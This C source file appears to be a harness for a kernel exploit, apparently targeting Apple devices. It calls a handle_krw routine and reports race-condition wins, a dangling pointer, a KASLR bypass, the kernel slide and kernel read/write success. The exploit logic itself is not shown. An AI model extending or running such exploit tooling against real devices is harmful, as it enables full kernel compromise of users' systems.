#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdio.h>

#include "handle_krw.h"
#include "sptm_compat.h"

static handle_krw_state_t *g_handle_result = NULL;
static char g_handle_summary[1024] = "not-run";

const char *b27_handle_krw(void) {
    if (g_handle_result == NULL) {
        g_handle_result = (handle_krw_state_t *)calloc(1, sizeof(handle_krw_state_t));
    }
    if (g_handle_result == NULL) return "alloc-failed";
    memset(g_handle_result, 0, sizeof(handle_krw_state_t));
    handle_krw_result_t status = handle_krw_init(g_handle_result);
    snprintf(g_handle_summary, sizeof(g_handle_summary),
             "handle_krw status=%d attempts=%d wins=%d dangling=%d kaslr=%d slide=0x%llx kobj=0x%llx kread=%d kwrite=%d elapsed=%llums",
             (int)status,
             g_handle_result->race_attempts,
             g_handle_result->race_wins,
             (int)g_handle_result->dangling_captured,
             (int)g_handle_result->kaslr_defeated,
             (unsigned long long)g_handle_result->kernel_slide,
             (unsigned long long)g_handle_result->kobj_addr,
             (int)g_handle_result->kread_ok,
             (int)g_handle_result->kwrite_ok,
             (unsigned long long)g_handle_result->elapsed_ms);
    return g_handle_summary;
}

const char *b27_handle_krw_log(void) {
    return g_handle_result ? g_handle_result->logbuf : "";
}
